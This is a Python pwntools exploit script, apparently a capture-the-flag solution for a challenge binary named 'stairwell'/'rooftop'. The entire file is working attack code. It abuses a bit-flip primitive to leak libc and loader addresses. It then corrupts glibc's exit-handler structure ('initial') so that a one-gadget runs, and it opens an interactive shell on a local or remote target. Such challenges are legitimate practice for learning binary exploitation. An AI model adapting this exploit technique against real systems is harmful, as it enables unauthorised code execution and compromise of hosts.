from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./stairwell"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)
ld = ELF("./ld-linux-x86-64.so.2", checksec=False)

gad1 = 0xd8131 # rcx = null, r9 = null
gad2 = 0xf4b22 #
gad3 = 0xf4b2a
gad4 = 0xf4b2f

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    import shutil
    # the binaries ask for their loader and libc in /tmp, and rooftop changes the libc copy there
    for name in ("libc.so.6", "ld-linux-x86-64.so.2"):
        shutil.copy(name, "/tmp/" + name)
    return process("./rooftop")

chall = conn()

def se(_data):
    chall.send(_data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def narrate(count):
    for _ in range(count):
        se(b'\n')

def shoot(addr, bitidx):
    if isinstance(addr, int):
        addr = hex(addr).encode()
    elif isinstance(addr, str):
        addr = addr.encode()

    sa(b"X coordinate: ", addr)
    sa(b"Y coordinate: ", str(bitidx).encode())

def flip_bit_1(addr, mask):
    ret = 0
    for i in range(64):
        if (mask >> i) & 1 == 1:
            shoot(addr + i // 8, i % 8)
            ret += 1
    return ret

def main():
    global chall
    while(True):
        libc.address = 0
        ld.address = 0
        narrate(7)
        shoot(libc.address + 0xd80f5, 4)
        narrate(8)
        chall.recvuntil(b'You start seeing weird symbols.>')
        libc_leak = u64(chall.recvn(8))
        libc.address = libc_leak - libc.sym.read
        log.info(f"Libc leak: {hex(libc.address)}")
        chall.recvn(1)  # newline
        ld_leak = u64(chall.recvn(8))
        ld.address = ld_leak - 0x36000
        log.info(f"ld leak: {hex(ld.address)}")
        gadget = libc.address + gad1
        current_exit = ld.address + 0x5c00
        num_bit = gadget ^ current_exit
        num_bit = num_bit.bit_count()
        log.info(f"gadget: {hex(gadget)}")
        log.info(f"current_exit: {hex(current_exit)}")
        log.info(f"target flip binary: {hex(gadget ^ current_exit)} - {num_bit} bits")
        if num_bit <= 9:
            break
        chall.close()       # too many different bits: start again with new addresses
        chall = conn()
    narrate(3)
    result = flip_bit_1(libc.sym['initial'] + 0x18, (gadget ^ current_exit) << 0x11)
    if result < 9:
        log.info(f"Flipped {result} bits")
        for i in range(9 - result):
            shoot(libc.sym['initial'] + 0x30, 0)
    chall.interactive()
    chall.close()

if __name__ == "__main__":
    main()
